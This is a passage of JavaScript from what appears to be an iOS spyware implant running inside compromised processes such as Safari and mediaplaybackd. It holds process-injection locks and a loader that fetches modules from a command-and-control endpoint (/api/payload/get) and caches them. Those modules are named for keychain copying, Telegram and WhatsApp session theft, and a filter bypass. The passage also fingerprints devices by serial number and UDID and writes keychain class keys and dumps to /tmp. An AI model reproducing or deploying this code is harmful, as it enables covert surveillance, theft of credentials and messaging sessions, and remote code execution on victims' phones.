            let alive = fcall(func_resolve("kill"), BigInt(hp), 0n);
            if (alive !== 0n) {
              try { fcall(func_resolve("unlink"), get_cstring(path)); } catch (_) {}
              continue;
            }
          }
          let pts = Number(po.ts) || 0;
          if (pts > 0 && (Date.now() - pts) > staleMs) {
            try { fcall(func_resolve("unlink"), get_cstring(path)); } catch (_) {}
            continue;
          }
        } catch (_) {}
      }
      try { fcall(USLEEP, 200000n); } catch (_) {
        try { fcall(SLEEP, 1n); } catch (__) {}
      }
    }
    return { ok: false, error: "lock_timeout", path: path, target: tname, op: op };
  }
  function __peInjectLockRelease(target) {
    let path = __peInjectLockPath(String(target || "configd"));
    try { fcall(func_resolve("unlink"), get_cstring(path)); } catch (_) {}
  }
  globalThis.__peInjectLockAcquire = __peInjectLockAcquire;
  globalThis.__peInjectLockRelease = __peInjectLockRelease;
  globalThis.__peInjectLockPath = __peInjectLockPath;
  function __peCacheSafeName(name) {
    return String(name || "x").replace(/[^a-zA-Z0-9._-]/g, "_");
  }
  function __peCachePath(name) {
    return PE_CACHE_DIR + "/" + __peCacheSafeName(name);
  }
  function __peReadFileUtf8(path, maxn) {
    try {
      maxn = maxn || (4 * 1024 * 1024);
      let fd = fopen(get_cstring(path), get_cstring("rb"));
      if (!fd || fd === 0n) return "";
      let buf = calloc(1n, BigInt(maxn + 8));
      let FREAD = func_resolve("fread");
      let n = fcall(FREAD, buf, 1n, BigInt(maxn), fd);
      fclose(fd);
      if (!n || n <= 0n) {
        free(buf);
        return "";
      }
      let out = "";
      let nr = Number(n);
      if (!Number.isFinite(nr) || nr < 0) {
        free(buf);
        return "";
      }
      if (nr > maxn) nr = maxn;
      let arr = new Array(nr);
      for (let i = 0; i < nr; i++) {
        let qword = uread64(buf + BigInt(i & ~7));
        let b = Number((qword >> BigInt((i & 7) * 8)) & 0xffn);
        arr[i] = String.fromCharCode(b);
      }
      free(buf);
      return arr.join("");
    } catch (_) {
      return "";
    }
  }
  function __peWriteFileUtf8(path, text) {
    try {
      let body = String(text || "");
      let p = String(path || "");
      if (!p) return false;
      // Prefer open/write - fopen+get_cstring has failed mid-pipeline for /tmp/c2_ipc mods.
      try {
        let OPEN = func_resolve("open");
        let WRITE = func_resolve("write");
        let CLOSE = func_resolve("close");
        let FCHMOD = func_resolve("fchmod");
        // O_WRONLY|O_CREAT|O_TRUNC = 0x601; mode 0644
        let fd = fcall(OPEN, get_cstring(p), 0x601n, 0x1a4n);
        if (fd >= 0n) {
          if (body.length > 0) {
            let wbuf = get_cstring(body);
            if (!wbuf) { try { fcall(CLOSE, fd); } catch (_) {} return false; }
            fcall(WRITE, fd, wbuf, BigInt(body.length));
          }
          try { if (FCHMOD) fcall(FCHMOD, fd, 0x1a4n); } catch (_) {}
          fcall(CLOSE, fd);
          return true;
        }
      } catch (_) {}
      let fd2 = fopen(get_cstring(p), get_cstring("wb"));
      if (!fd2 || fd2 === 0n) return false;
      if (body.length > 0) {
        let wbuf2 = get_cstring(body);
        if (!wbuf2) { fclose(fd2); return false; }
        fwrite(wbuf2, 1n, BigInt(body.length), fd2);
      }
      fclose(fd2);
      return true;
    } catch (_) {
      return false;
    }
  }
  function __peCacheRead(name, minLen) {
    minLen = minLen || 2000;
    try {
      let src = __peReadFileUtf8(__peCachePath(name), 4 * 1024 * 1024);
      if (!src || src.length < minLen) return "";
      if (src.indexOf(" omitted") >= 0) return "";
      return src;
    } catch (_) {
      return "";
    }
  }
  function __peCacheWrite(name, src, extra) {
    try {
      try { fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff); } catch (_) {}
      try { fcall(func_resolve("mkdir"), get_cstring(PE_CACHE_DIR), 0x1ff); } catch (_) {}
      let body = String(src || "");
      if (body.length < 2000) return false;
      let ok = __peWriteFileUtf8(__peCachePath(name), body);
      if (ok) {
        try {
          let meta = {
            name: String(name || ""),
            len: body.length,
            ts: Date.now()
          };
          if (extra && extra.sha256) meta.sha256 = String(extra.sha256);
          if (extra && extra.size != null) meta.size = Number(extra.size) || body.length;
          __peWriteFileUtf8(__peCachePath(name) + ".meta", JSON.stringify(meta));
        } catch (_) {}
      }
      return ok;
    } catch (_) {
      return false;
    }
  }
  function __peCacheUnlink(name) {
    try { fcall(func_resolve("unlink"), get_cstring(__peCachePath(name))); } catch (_) {}
    try { fcall(func_resolve("unlink"), get_cstring(__peCachePath(name) + ".meta")); } catch (_) {}
  }
  function __peCacheAgeMs(name) {
    try {
      let metaRaw = __peReadFileUtf8(__peCachePath(name) + ".meta", 4096);
      if (!metaRaw) return -1;
      let meta = JSON.parse(metaRaw);
      let ts = Number(meta && meta.ts) || 0;
      if (!(ts > 0)) return -1;
      let age = Date.now() - ts;
      return age >= 0 ? age : -1;
    } catch (_) {
      return -1;
    }
  }
  function __peCacheIsFresh(name, maxAgeMs) {
    maxAgeMs = Number(maxAgeMs);
    if (!(maxAgeMs > 0)) maxAgeMs = PE_AGENT_CACHE_TTL_MS;
    let age = __peCacheAgeMs(name);
    return age >= 0 && age < maxAgeMs;
  }
  globalThis.__peCacheAgeMs = __peCacheAgeMs;
  globalThis.__peCacheIsFresh = __peCacheIsFresh;
  globalThis.PE_AGENT_CACHE_TTL_MS = PE_AGENT_CACHE_TTL_MS;
  function __peHeartbeatAgeMs(path) {
    try {
      let raw = __peReadFileUtf8(path || PE_HEARTBEAT_PATH, 512);
      if (!raw) return -1;
      let o = JSON.parse(String(raw).trim());
      let ts = Number(o && o.ts) || 0;
      if (!(ts > 0)) return -1;
      let age = Date.now() - ts;
      return age >= 0 ? age : -1;
    } catch (_) {
      return -1;
    }
  }
  function __peLiveWorkerHoldingLock(holderPid) {
    // Prefer pe.heartbeat freshness (no bare TTL on pe.lock - live listen may run hours).
    let age = __peHeartbeatAgeMs(PE_HEARTBEAT_PATH);
    if (age >= 0 && age < PE_LOCK_HB_STALE_MS) {
      try {
        let raw = __peReadFileUtf8(PE_HEARTBEAT_PATH, 512);
        let o = JSON.parse(String(raw).trim());
        let hbp = Number(o && o.pid) || 0;
        if (hbp > 0 && holderPid > 0 && hbp !== holderPid) return false;
      } catch (_) {}
      return true;
    }
    return false;
  }
  function __peTryAcquireListenLock() {
    // Align CorePayload /var/tmp/pl.core.lock - one live pe listen.
    // Lock body: "pid\\ntoken\\nts\\n". Steal when holder dead OR pe.heartbeat stale/missing
    // (file can linger forever; no wall-clock TTL alone - that would kill long-lived listen).
    try {
      try { fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff); } catch (_) {}
      let myPid = Number(fcall(GETPID));
      let OPEN = func_resolve("open");
      // O_WRONLY|O_CREAT|O_EXCL = 0xA01; mode 0644
      let fd = fcall(OPEN, get_cstring(PE_LOCK_PATH), 0xA01n, 0x1a4n);
      if (fd >= 0n) {
        let tok = String(Date.now().toString(16)) + String((Math.random() * 1e9) | 0);
        globalThis.__pe_lock_token = tok;
        let body = String(myPid) + "\n" + tok + "\n" + String(Date.now()) + "\n";
        fcall(func_resolve("write"), fd, get_cstring(body), BigInt(body.length));
        close(fd);
        return { ok: true, stole: false, pid: myPid, token: tok };
      }
      let prev = __peReadFileUtf8(PE_LOCK_PATH, 128).trim();
      let lines = String(prev || "").split("\n");
      let oldPid = parseInt(lines[0] || "", 10) || 0;
      let oldTok = String(lines[1] || "").trim();
      if (oldPid > 0 && oldPid === myPid) {
        // Same JS realm handoff (start->listen): token matches.
        if (oldTok && globalThis.__pe_lock_token && oldTok === globalThis.__pe_lock_token) {
          return { ok: true, stole: false, pid: myPid, reown: true, token: oldTok };
        }
        // Fresh Safari re-eval into same process: only refuse if pe_worker heartbeat still live.
        if (__peLiveWorkerHoldingLock(oldPid)) {
          return { ok: false, holder: oldPid, pid: myPid, error: "same_pid_live_hb", token: oldTok };
        }
        // Heartbeat stale/missing -> previous JS died; steal lock in this realm.
      } else if (oldPid > 0 && oldPid !== myPid) {
        let alive = fcall(func_resolve("kill"), BigInt(oldPid), 0n);
        if (alive === 0n && __peLiveWorkerHoldingLock(oldPid)) {
          return { ok: false, holder: oldPid, pid: myPid };
        }
        // Holder pid dead, or alive but no fresh pe.heartbeat -> steal.
      }
      try { fcall(func_resolve("unlink"), get_cstring(PE_LOCK_PATH)); } catch (_) {}
      fd = fcall(OPEN, get_cstring(PE_LOCK_PATH), 0xA01n, 0x1a4n);
      if (fd >= 0n) {
        let tok2 = String(Date.now().toString(16)) + String((Math.random() * 1e9) | 0);
        globalThis.__pe_lock_token = tok2;
        let body2 = String(myPid) + "\n" + tok2 + "\n" + String(Date.now()) + "\n";
        fcall(func_resolve("write"), fd, get_cstring(body2), BigInt(body2.length));
        close(fd);
        return { ok: true, stole: true, pid: myPid, stale: oldPid, token: tok2 };
      }
      return { ok: false, error: "lock_busy", pid: myPid };
    } catch (e) {
      return { ok: true, warn: String(e) };
    }
  }
  globalThis.__peHeartbeatAgeMs = __peHeartbeatAgeMs;
  globalThis.__peLiveWorkerHoldingLock = __peLiveWorkerHoldingLock;
  globalThis.PE_LOCK_HB_STALE_MS = PE_LOCK_HB_STALE_MS;
  globalThis.__peCacheRead = __peCacheRead;
  globalThis.__peCacheWrite = __peCacheWrite;
  globalThis.__peCacheUnlink = __peCacheUnlink;
  globalThis.__peTryAcquireListenLock = __peTryAcquireListenLock;

  // Hot-slot registry: L1 mem -> L2 disk cache -> L3 /api/payload/get (see src/pe_slot_loader.js).
  if (!globalThis.__peSlotLoaderReady) {
    globalThis.__peSlotLoaderReady = true;
    globalThis.PE_SLOT_TABLE = globalThis.PE_SLOT_TABLE || {
      "c2_bootstrap.js": { minLen: 2000, omit: "c2_bootstrap omitted" },
      "c2_agent.js": { minLen: 2000, omit: "c2_agent omitted" },
      "MigFilterBypassThread.js": { minLen: 2000, omit: "MigFilterBypassThread omitted" },
      "c2_probe.js": { minLen: 200, omit: "c2_probe omitted" },
      "session_telegram.js": { minLen: 500, omit: "session_telegram omitted" },
      "session_whatsapp.js": { minLen: 500, omit: "session_whatsapp omitted" },
      "session_probe.js": { minLen: 200, omit: "session_probe omitted" },
      "keychain_copier.js": { minLen: 500, omit: "keychain_copier omitted" },
      "pe_dbg_tcp.js": { minLen: 200, omit: "pe_dbg_tcp omitted" },
      "pe_direct.js": { minLen: 1000, omit: "pe_direct omitted" },
      "pe_session_eval.js": { minLen: 200, omit: "pe_session_eval omitted" },
      "loader.js": { minLen: 500, omit: "loader.js omitted" }
    };
    globalThis.peResolveModule = function peResolveModule(name, opts) {
      opts = opts || {};
      let pname = String(name || "");
      if (pname.indexOf(".js") < 0) pname = pname + ".js";
      let meta = globalThis.PE_SLOT_TABLE[pname] || { minLen: opts.minLen || 80, omit: opts.omit || " omitted" };
      let memKey = "__pe_slot_" + pname.replace(/[^a-zA-Z0-9._-]/g, "_");
      let forceNet = !!opts.forceNet;
      // c2_agent.js: on-device cache must be <5m old; else re-pull and overwrite.
      let agentTtl = pname === "c2_agent.js";
      let agentStale = false;
      if (agentTtl && !forceNet) {
        let age = typeof __peCacheAgeMs === "function" ? __peCacheAgeMs(pname) : -1;
        if (age < 0 || age >= PE_AGENT_CACHE_TTL_MS) {
          agentStale = true;
          forceNet = true;
        }
      }
      function valid(src) {
        if (!src || src.length < (meta.minLen || 80)) return false;
        if (meta.omit && src.indexOf(meta.omit) >= 0) return false;
        return true;
      }
      if (!forceNet) {
        try {
          let mem = globalThis[memKey];
          if (valid(mem)) return { ok: true, src: String(mem), via: "mem", name: pname };
        } catch (_) {}
      }
      if (!forceNet && opts.embedded) {
        let emb = String(opts.embedded || "");
        if (valid(emb)) {
          globalThis[memKey] = emb;
          try { __peCacheWrite(pname, emb); } catch (_) {}
          return { ok: true, src: emb, via: "embed", name: pname };
        }
      }
      if (!forceNet) {
        try {
          let disk = __peCacheRead(pname, meta.minLen || 80);
          if (valid(disk)) {
            globalThis[memKey] = disk;
            return { ok: true, src: disk, via: "disk", name: pname };
          }
        } catch (_) {}
      }
      let httpPost = typeof __peHttpPostJson === "function" ? __peHttpPostJson : globalThis.__peHttpPostJson;
      if (typeof httpPost !== "function") {
        if (agentStale) {
          try {
            let diskFb = __peCacheRead(pname, meta.minLen || 80);
            if (valid(diskFb)) {
              globalThis[memKey] = diskFb;
              return { ok: true, src: diskFb, via: "disk_stale", name: pname };
            }
          } catch (_) {}
        }
        return { ok: false, error: "no_http", name: pname };
      }
      let idn = (typeof pePayloadIdentity === "function" ? pePayloadIdentity : globalThis.pePayloadIdentity)() || {};
      let resp = httpPost("/api/payload/get", JSON.stringify({
        name: pname,
        uid: idn.uid || idn.uuid || "",
        uuid: idn.uuid || idn.uid || "",
        device_code: idn.device_code || idn.uuid || "",
        plain: 1
      }));
      if (!resp || resp.length < 20) {
        if (agentStale) {
          try {
            let diskFb2 = __peCacheRead(pname, meta.minLen || 80);
            if (valid(diskFb2)) {
              globalThis[memKey] = diskFb2;
              return { ok: true, src: diskFb2, via: "disk_stale", name: pname };
            }
          } catch (_) {}
        }
        return { ok: false, error: "payload_empty", name: pname };
      }
      let obj = null;
      try { obj = JSON.parse(resp); } catch (_) { return { ok: false, error: "payload_json", name: pname }; }
      let src = (obj && obj.src) ? String(obj.src) : "";
      if (!valid(src)) return { ok: false, error: "payload_short", name: pname, len: src.length };
      globalThis[memKey] = src;
      try { __peCacheWrite(pname, src, { sha256: obj && obj.sha256, size: obj && obj.size }); } catch (_) {}
      return { ok: true, src: src, via: agentStale ? "net_refresh" : "net", name: pname };
    };
    globalThis.peEnsureModule = globalThis.peResolveModule;
  }

  // Partner-aligned device identity (aa1/wap/CorePayload): uuid := SerialNumber when known.
  // PE-direct fallback: durable peid-* per handset (multi-device lab); never IOKit from mpd listen.
  let PE_DEVICE_PATH = "/tmp/c2_ipc/device.json";
  let PE_PERSIST_ID_PATH = "/var/mobile/Media/.c2_pe_device_id";
  function __peIsPidPlaceholder(dc) {
    return dc === "pe" || /^pe-\d+$/.test(String(dc || "")) || /^sb-\d+$/.test(String(dc || ""));
  }
  function __peValidPeid(s) {
    s = String(s || "").trim();
    return s.length >= 10 && s.indexOf("peid-") === 0 && /^peid-[0-9a-f]+$/i.test(s);
  }
  function __peIsRealIokitUuid(s) {
    s = String(s || "").trim();
    if (!s || __peIsPidPlaceholder(s) || __peValidPeid(s)) return false;
    return /^[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}$/.test(s);
  }
  function __peIdsRank(ids) {
    if (!ids) return 0;
    if (ids.serial || ids.source === "serial") return 4;
    if (ids.source === "iokit_uuid" || __peIsRealIokitUuid(ids.platform_uuid) || __peIsRealIokitUuid(ids.uuid))
      return 3;
    if (ids.source === "unique" && ids.unique) return 3;
    if (__peValidPeid(ids.peid || ids.uuid) || ids.source === "peid") return 2;
    if (__peIsPidPlaceholder(ids.uuid) || ids.source === "pe_pid") return 1;
    return 0;
  }
  function __peKeepPeidOn(ids) {
    ids = ids && typeof ids === "object" ? ids : {};
    if (__peValidPeid(ids.peid)) return ids;
    let peid = "";
    try {
      let persist = String(__peReadFileUtf8(PE_PERSIST_ID_PATH, 128) || "").trim();
      if (__peValidPeid(persist)) peid = persist;
    } catch (_) {}
    if (!peid) {
      try {
        let disk = peReadDeviceJson();
        if (disk && __peValidPeid(disk.peid)) peid = String(disk.peid);
        else if (disk && __peValidPeid(disk.uuid) && disk.source === "peid") peid = String(disk.uuid);
      } catch (_) {}
    }
    if (!peid) {
      try {
        let g = globalThis.__pe_device_ids;
        if (g && __peValidPeid(g.peid)) peid = String(g.peid);
      } catch (_) {}
    }
    if (peid) ids.peid = peid;
    return ids;
  }
  function peReadDeviceJson() {
    try {
      let cached = __peReadFileUtf8(PE_DEVICE_PATH, 4096);
      if (!cached) return null;
      let o = JSON.parse(cached);
      return o && typeof o === "object" ? o : null;
    } catch (_) {
      return null;
    }
  }
  function peIdentityReadyFrom(ids) {
    ids = ids || globalThis.__pe_device_ids;
    if (!ids) ids = peReadDeviceJson();
    if (!ids) return false;
    return ids.source === "iokit_uuid" || __peIsRealIokitUuid(ids.platform_uuid) || __peIsRealIokitUuid(ids.uuid);
  }
  globalThis.__peIsRealIokitUuid = __peIsRealIokitUuid;
  globalThis.__peIdsRank = __peIdsRank;
  globalThis.__peKeepPeidOn = __peKeepPeidOn;
  globalThis.peReadDeviceJson = peReadDeviceJson;
  globalThis.peIdentityReadyFrom = peIdentityReadyFrom;
  function __peGenPeid(N) {
    let pid = 0;
    try { pid = Number(fcall(GETPID)); } catch (_) { pid = 0; }
    let ts = Date.now();
    let mix = (ts ^ (pid * 2654435761)) >>> 0;
    try {
      let p = N.callSymbol("calloc", 1, 8);
      if (p && p !== 0n) {
        mix = (mix ^ Number(p & 0xffffffffn)) >>> 0;
        try { N.callSymbol("free", p); } catch (_) {}
      }
    } catch (_) {}
    let hex = (ts.toString(16) + mix.toString(16) + pid.toString(16)).replace(/[^0-9a-f]/gi, "");
    while (hex.length < 32) hex += "0";
    return "peid-" + hex.slice(0, 32);
  }
  function peEnsurePersistentDeviceId(N) {
    try {
      if (globalThis.__pe_peid_ready && globalThis.__pe_device_ids && globalThis.__pe_device_ids.peid)
        return globalThis.__pe_device_ids;
    } catch (_) {}
    let peid = "";
    try {
      peid = String(__peReadFileUtf8(PE_PERSIST_ID_PATH, 128) || "").trim();
    } catch (_) {}
    try {
      let disk = peReadDeviceJson();
      if (disk && peIdentityReadyFrom(disk)) {
        disk = __peKeepPeidOn(disk);
        globalThis.__pe_device_ids = disk;
        globalThis.__pe_peid_ready = true;
        try { __peWriteFileUtf8(PE_DEVICE_PATH, JSON.stringify(disk)); } catch (_) {}
        LOG("[PE-ID] adopt agent uuid=" + disk.uuid + " peid=" + (disk.peid || "") + " source=" + disk.source);
        return disk;
      }
      if (disk && __peValidPeid(disk.peid)) peid = String(disk.peid);
      else if (disk && __peValidPeid(disk.uuid) && disk.source === "peid") peid = String(disk.uuid);
    } catch (_) {}
    if (!__peValidPeid(peid)) peid = __peGenPeid(N);
    let cur = globalThis.__pe_device_ids || {};
    try {
      let cached = peReadDeviceJson();
      if (cached) {
        if (peIdentityReadyFrom(cached) || cached.serial || cached.source === "serial" || cached.source === "unique") {
          globalThis.__pe_peid_ready = true;
          globalThis.__pe_device_ids = cached;
          return cached;
        }
        cur = cached;
      }
    } catch (_) {}
    let ids = {
      uuid: String(cur.serial || cur.uuid || peid),
      serial: String(cur.serial || ""),
      unique: String(cur.unique || ""),
      peid: String(peid),
      ts: Date.now(),
      source: cur.serial ? "serial" : (cur.unique ? "unique" : "peid")
    };
    if (ids.serial) ids.uuid = ids.serial;
    else if (!ids.uuid || __peIsPidPlaceholder(ids.uuid)) ids.uuid = peid;
    try {
      let disk = peReadDeviceJson();
      if (disk && __peIdsRank(disk) > __peIdsRank(ids)) {
        disk = __peKeepPeidOn(disk);
        if (!__peValidPeid(disk.peid) && __peValidPeid(ids.peid)) disk.peid = ids.peid;
        globalThis.__pe_device_ids = disk;
        globalThis.__pe_peid_ready = true;
        try { __peWriteFileUtf8(PE_DEVICE_PATH, JSON.stringify(disk)); } catch (_) {}
        LOG("[PE-ID] keep disk uuid=" + disk.uuid + " peid=" + (disk.peid || "") + " source=" + disk.source);
        return disk;
      }
    } catch (_) {}
    globalThis.__pe_device_ids = ids;
    globalThis.__pe_peid_ready = true;
    try {
      __peWriteFileUtf8(PE_PERSIST_ID_PATH, peid + "\n");
    } catch (_) {}
    try {
      try { fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff); } catch (_) {}
      __peWriteFileUtf8(PE_DEVICE_PATH, JSON.stringify(ids));
    } catch (_) {}
    LOG("[PE-ID] peid ready uuid=" + ids.uuid + " peid=" + peid + " source=" + ids.source);
    return ids;
  }
  globalThis.peEnsurePersistentDeviceId = peEnsurePersistentDeviceId;
  function __peMgCopyAnswer(N, key, outBuf, outSz) {
    try {
      let h = N.callSymbol("dlopen", "/usr/lib/libMobileGestalt.dylib", 1);
      if (!h || h === 0n) return "";
      let MG = N.callSymbol("dlsym", h, "MGCopyAnswer");
      let cf = N.callSymbol("dlopen", "/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", 1);
      if (!MG || MG === 0n || !cf || cf === 0n) return "";
      let CFCreate = N.callSymbol("dlsym", cf, "CFStringCreateWithCString");
      let CFGet = N.callSymbol("dlsym", cf, "CFStringGetCString");
      let CFRel = N.callSymbol("dlsym", cf, "CFRelease");
      if (!CFCreate || CFCreate === 0n || !CFGet || CFGet === 0n) return "";
      let k = fcall(CFCreate, 0n, get_cstring(key), 0x08000100n);
      if (!k || k === 0n) return "";
      let ans = fcall(MG, k);
      try { if (CFRel && CFRel !== 0n) fcall(CFRel, k); } catch (_) {}
      if (!ans || ans === 0n) return "";
      let ok = fcall(CFGet, ans, outBuf, BigInt(outSz), 0x08000100n);
      try { if (CFRel && CFRel !== 0n) fcall(CFRel, ans); } catch (_) {}
      if (!ok || ok === 0n) return "";
      return N.readString(outBuf, outSz) || "";
    } catch (_) {
      return "";
    }
  }
  function __peIokitSerial(N, outBuf, outSz) {
    try {
      let iokit = N.callSymbol("dlopen", "/System/Library/Frameworks/IOKit.framework/IOKit", 1);
      let cf = N.callSymbol("dlopen", "/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", 1);
      if (!iokit || iokit === 0n || !cf || cf === 0n) return "";
      let IOServiceMatching = N.callSymbol("dlsym", iokit, "IOServiceMatching");
      let IOServiceGetMatchingService = N.callSymbol("dlsym", iokit, "IOServiceGetMatchingService");
      let IORegistryEntryCreateCFProperty = N.callSymbol("dlsym", iokit, "IORegistryEntryCreateCFProperty");
      let IOObjectRelease = N.callSymbol("dlsym", iokit, "IOObjectRelease");
      let CFCreate = N.callSymbol("dlsym", cf, "CFStringCreateWithCString");
      let CFGet = N.callSymbol("dlsym", cf, "CFStringGetCString");
      let CFRel = N.callSymbol("dlsym", cf, "CFRelease");
      if (!IOServiceMatching || !IOServiceGetMatchingService || !IORegistryEntryCreateCFProperty || !CFCreate || !CFGet)
        return "";
      let matching = fcall(IOServiceMatching, get_cstring("IOPlatformExpertDevice"));
      if (!matching || matching === 0n) return "";
      let svc = fcall(IOServiceGetMatchingService, 0n, matching);
      if (!svc || svc === 0n) return "";
      let key = fcall(CFCreate, 0n, get_cstring("IOPlatformSerialNumber"), 0x08000100n);
      if (!key || key === 0n) {
        try { if (IOObjectRelease) fcall(IOObjectRelease, svc); } catch (_) {}
        return "";
      }
      let prop = fcall(IORegistryEntryCreateCFProperty, svc, key, 0n, 0n);
      try { if (CFRel) fcall(CFRel, key); } catch (_) {}
      try { if (IOObjectRelease) fcall(IOObjectRelease, svc); } catch (_) {}
      if (!prop || prop === 0n) return "";
      let ok = fcall(CFGet, prop, outBuf, BigInt(outSz), 0x08000100n);
      try { if (CFRel) fcall(CFRel, prop); } catch (_) {}
      if (!ok || ok === 0n) return "";
      return N.readString(outBuf, outSz) || "";
    } catch (_) {
      return "";
    }
  }
  function peResolveDeviceIds(N, opts) {
    // uuid = SerialNumber when known; pe (mediaplaybackd) must NOT call MG/IOKit on the
    // cold path - both lab phones hung forever after "settle 3s before stub" with no
    // further pelog (blocked stub inject -> no beacon -> empty device list).
    // Default: cache or pe-<pid>; allowNative=true only if a safer context needs it.
    // SpringBoard bootstrap upgrades device.json to SerialNumber after stub inject.
    opts = opts || {};
    let allowNative = opts.allowNative === true;
    try {
      if (globalThis.__pe_device_ids && globalThis.__pe_device_ids.uuid) {
        let cur = globalThis.__pe_device_ids;
        if (peIdentityReadyFrom(cur) || cur.serial || cur.source === "serial" || cur.source === "unique")
          return cur;
      }
    } catch (_) {}
    try {
      let cached = peReadDeviceJson();
      if (cached && cached.uuid) {
        if (peIdentityReadyFrom(cached) || cached.serial || cached.source === "serial" ||
            cached.source === "unique") {
          globalThis.__pe_device_ids = cached;
          return cached;
        }
        if (!allowNative) {
          globalThis.__pe_device_ids = cached;
          return cached;
        }
      }
    } catch (_) {}
    let serial = "";
    let unique = "";
    if (allowNative) {
      try {
        let buf = N.callSymbol("calloc", 1, 128);
        if (buf && buf !== 0n) {
          // Prefer IOKit (aa1); MGCopyAnswer from mpd has hung the worker
          serial = __peIokitSerial(N, buf, 120) || "";
          if (!serial) serial = __peMgCopyAnswer(N, "SerialNumber", buf, 120) || "";
          unique = __peMgCopyAnswer(N, "UniqueDeviceID", buf, 120) || "";
          try { N.callSymbol("free", buf); } catch (_) {}
        }
      } catch (_) {}
    }
    let pePid = 0;
    try { pePid = Number(fcall(GETPID)); } catch (_) { pePid = 0; }
    let peid = "";
    if (!serial && !unique) {
      try {
        let ensured = peEnsurePersistentDeviceId(N);
        if (ensured) {
          if (ensured.serial) return ensured;
          peid = String(ensured.peid || ensured.uuid || "");
          if (!__peValidPeid(peid) && __peValidPeid(ensured.uuid)) peid = ensured.uuid;
        }
      } catch (_) {}
    }
    let uuid = serial || unique || peid || ("pe-" + pePid);
    let ids = {
      uuid: String(uuid),
      serial: String(serial || ""),
      unique: String(unique || ""),
      peid: String(peid || ""),
      ts: Date.now(),
      source: serial ? "serial" : (unique ? "unique" : (peid ? "peid" : "pe_pid"))
    };
    globalThis.__pe_device_ids = ids;
    try {
      try { fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff); } catch (_) {}
      __peWriteFileUtf8(PE_DEVICE_PATH, JSON.stringify(ids));
    } catch (_) {}
    return ids;
  }
  function peProbeSerialIokitOnce(N) {
    // IOKit serial from mediaplaybackd listen loop hangs the worker (lab boot #3).
    try {
      if (globalThis.PE_DIRECT_PIPELINE === true || globalThis.PE_SKIP_BS_INJECT === true)
        return globalThis.__pe_device_ids || null;
    } catch (_) {}
    try {
      if (globalThis.__pe_serial_probed) return globalThis.__pe_device_ids || null;
      globalThis.__pe_serial_probed = true;
      let cur = peResolveDeviceIds(N, { allowNative: false });
      if (cur && cur.serial && cur.source !== "pe_pid") return cur;
      let buf = N.callSymbol("calloc", 1, 128);
      let serial = __peIokitSerial(N, buf, 120) || "";
      try { N.callSymbol("free", buf); } catch (_) {}
      if (!serial) {
        LOG("[PE-LISTEN] serial iokit probe miss");
        return cur;
      }
      let ids = {
        uuid: String(serial),
        serial: String(serial),
        unique: (cur && cur.unique) || "",
        ts: Date.now(),
        source: "iokit"
      };
      globalThis.__pe_device_ids = ids;
      try {
        fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff);
        __peWriteFileUtf8(PE_DEVICE_PATH, JSON.stringify(ids));
      } catch (_) {}
      LOG("[PE-LISTEN] serial iokit probe ok uuid=" + serial);
      return ids;
    } catch (e) {
      LOG("[PE-LISTEN] serial iokit probe ERR: " + String(e).slice(0, 80));
      return null;
    }
  }
  globalThis.peProbeSerialIokitOnce = peProbeSerialIokitOnce;
  let PE_P7_CACHE_PATH = "/tmp/c2_ipc/p7.cache.json";
  let PE_WA_IDENTITY_PATH = "/tmp/wa_identity.json";
  let PE_P7_CLASSKEYS_PATH = "/tmp/p7_classkeys.json";
  let PE_P7_BLOB3_PATH = "/tmp/p7_blob3.json";
  let PE_P7_DUMP_PATH = "/tmp/keychain_c2_dump.json";
  function peP7FileHasHead(path, minLen) {
    try {
      let head = __peReadFileUtf8(path, Math.max(8, Number(minLen) || 64));
      return !!(head && head.length > 8);
    } catch (_) {
      return false;
    }
  }
  function peP7IdentityOnDisk() {
    return peP7FileHasHead(PE_WA_IDENTITY_PATH, 64);
  }
  function peP7ClassKeysOnDisk() {
    return peP7FileHasHead(PE_P7_CLASSKEYS_PATH, 64);
  }
  function peP7DumpOnDisk() {
    return peP7FileHasHead(PE_P7_DUMP_PATH, 64);
  }
  function peP7U8ToHex(u8) {
    if (!u8 || !u8.length) return "";
    let hx = "";
    for (let i = 0; i < u8.length; i++) hx += ("0" + u8[i].toString(16)).slice(-2);
    return hx;
  }
  function peP7WriteJsonTmp(path, obj) {
    try {
      __peWriteFileUtf8(path, JSON.stringify(obj) + "\n");
      return true;
    } catch (_) {
      return false;
    }
  }
  function peP7WriteClassKeysFile(metaKeys) {
    try {
      let keys = {};
      let n = 0;
      for (let ck in (metaKeys || {})) {
        if (!metaKeys[ck]) continue;
        keys[String(ck)] = peP7U8ToHex(metaKeys[ck]);
        n++;
      }
      let ok = peP7WriteJsonTmp(PE_P7_CLASSKEYS_PATH, {
        ts: Date.now(), source: "p7_4a", n: n, keys: keys
      });
      LOG("[P7] [4a] classkeys " + (ok ? "written" : "write_fail") + " n=" + n);
      return ok ? n : 0;
    } catch (e) {
      LOG("[P7] [4a] classkeys ERR: " + String(e).slice(0, 80));
      return 0;
    }
  }
  function peP7WriteBlob3File(blob3Map) {
    try {
      let n = 0;
      for (let k in (blob3Map || {})) n++;
      let ok = peP7WriteJsonTmp(PE_P7_BLOB3_PATH, {
        ts: Date.now(), source: "p7_4a", n: n, keys: blob3Map || {}
      });
      LOG("[P7] [4a] blob3 " + (ok ? "written" : "write_fail") + " n=" + n);
      return ok ? n : 0;
    } catch (e) {
      LOG("[P7] [4a] blob3 ERR: " + String(e).slice(0, 80));
      return 0;
    }
  }
  function peP7CacheLoad() {
    try {
      let raw = __peReadFileUtf8(PE_P7_CACHE_PATH, 4096);
      if (!raw) return null;
      return JSON.parse(raw);
    } catch (_) {
      return null;
    }
  }
  function peP7CacheSave(obj) {
    try {
      let o = obj || {};
      o.ts = Date.now();
      if (peP7IdentityOnDisk()) o.wa_identity = true;
      try { fcall(func_resolve("mkdir"), get_cstring("/tmp/c2_ipc"), 0x1ff); } catch (_) {}
      __peWriteFileUtf8(PE_P7_CACHE_PATH, JSON.stringify(o) + "\n");
    } catch (_) {}
  }
  globalThis.peP7CacheLoad = peP7CacheLoad;
